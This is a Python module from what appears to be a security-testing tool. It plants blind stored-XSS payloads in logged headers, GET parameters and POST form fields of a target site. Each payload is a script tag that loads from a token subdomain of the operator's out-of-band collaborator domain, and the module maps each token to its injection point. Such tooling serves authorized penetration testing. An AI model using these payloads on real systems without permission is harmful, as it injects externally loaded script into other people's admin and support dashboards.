"""Blind (stored) XSS planting — out-of-band only.

Reflected XSS is caught by the ``vulns`` module in-band; the expensive, high-paying
case is *blind* XSS that fires later in a place the tester never sees — an admin
log viewer, a support dashboard, a moderation queue. There is no in-band oracle
for that, so this module plants a payload that calls home to the operator's
collaborator (``--oast``) and records which injection point each unique token
belongs to. A hit on the collaborator confirms the bug and names the vector.

Every payload is inert until an authorized viewer renders it, and nothing is
destructive: each probe is a single ordinary request. Runs only when a
collaborator domain is configured.
"""

from __future__ import annotations

import secrets
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from reconic.core.model import Finding, Target
from reconic.core.surface import injectable_urls
from reconic.core.transport import Transport
from reconic.modules import register
from reconic.modules.base import Module

# Headers that are routinely logged and later rendered in internal dashboards.
_HEADER_VECTORS = ("User-Agent", "Referer", "X-Forwarded-For", "X-Forwarded-Host")
_MAX_URLS = 12
_MAX_FORMS = 8


def payload_for(token: str, oast: str) -> str:
    """An inert script tag whose src uniquely identifies this injection point."""
    return f"\"'></textarea><script src=//{token}.{oast}></script>"


def _set_param(url: str, name: str, value: str) -> str:
    parts = urlparse(url)
    params = [(k, value if k == name else v)
              for k, v in parse_qsl(parts.query, keep_blank_values=True)]
    return urlunparse(parts._replace(query=urlencode(params)))


@register
class BlindXssModule(Module):
    name = "blindxss"
    description = "Plant blind/stored XSS callbacks for out-of-band confirmation (--oast)"
    order = 75
    needs_transport = True

    async def run(self, target: Target, transport: Transport | None) -> None:
        assert transport is not None
        oast = self.settings.oast_domain
        if not oast:
            return

        probes: list[tuple[str, str]] = []  # (token, where)

        def probes_token() -> str:
            return f"b{secrets.token_hex(4)}"

        # --- header vectors against the base URL ---
        for header in _HEADER_VECTORS:
            token = probes_token()
            probes.append((token, f"header:{header}"))
            await transport.get(target.base_url,
                                headers={header: payload_for(token, oast)})

        # --- GET parameter vectors ---
        for url in injectable_urls(target, limit=_MAX_URLS):
            for name, _ in parse_qsl(urlparse(url).query, keep_blank_values=True):
                token = probes_token()
                probes.append((token, f"param:{name} @ {urlparse(url).path}"))
                await transport.get(_set_param(url, name, payload_for(token, oast)))

        # --- POST form field vectors ---
        forms = [f for f in target.of_kind("endpoint")
                 if f.data.get("source") == "form"
                 or f.data.get("method", "").lower() == "post"][:_MAX_FORMS]
        for form in forms:
            fields = form.data.get("params", [])
            if not fields:
                continue
            token = probes_token()
            probes.append((token, f"form:{','.join(fields)} @ {urlparse(form.value).path}"))
            body = {fld: payload_for(token, oast) for fld in fields}
            await transport.request("POST", form.value, data=body)

        if probes:
            mapping = "; ".join(f"{t}={w}" for t, w in probes)
            target.add(Finding(
                module=self.name, kind="blindxss_probe",
                value=f"{len(probes)} blind-XSS payload(s) planted, calling *.{oast}",
                data={"note": "Watch your collaborator; a hit confirms stored XSS. "
                              "The subdomain token names the injection point.",
                      "tokens": mapping},
                severity="info"))
